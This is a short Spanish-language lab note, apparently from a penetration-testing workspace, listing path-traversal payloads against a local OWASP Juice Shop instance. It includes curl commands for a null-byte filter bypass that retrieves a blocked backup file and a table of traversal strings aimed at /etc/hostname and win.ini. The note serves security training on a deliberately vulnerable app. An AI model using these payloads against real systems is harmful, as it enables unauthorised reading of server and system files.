# Payloads — path-traversal

> **Resuelto y verificado en v20.5.0:** `Projects/juice-shop/findings/08-null-byte.md`.
> El resto de payloads de esta página no se ha ejecutado.

## Null byte en `/ftp`
```bash
BASE=http://localhost:3000
curl -s -o /dev/null -w '%{http_code}\n' "$BASE/ftp/package.json.bak"            # control: 403
curl -s "$BASE/ftp/package.json.bak%2500.md" | head -5                            # bypass: 200
```
`%2500` se decodifica a `%00`; la extensión final `.md` pasa el filtro y luego el
servidor corta en `%00`.

## Variantes de ruta (usa `curl --path-as-is`)
| Técnica | Payload |
|---|---|
| Clásico | `../../../etc/hostname` |
| Codificado | `..%2f..%2fetc%2fhostname` |
| Doble codificación | `..%252f..%252fetc%252fhostname` |
| Filtro no recursivo | `....//....//etc/hostname` |
| Windows | `..\..\windows\win.ini` |
| Ruta absoluta | `/etc/hostname` |

Listas: `/usr/share/seclists/Fuzzing/LFI/`. Primitiva:
`primitives/by-class/path-traversal/`.
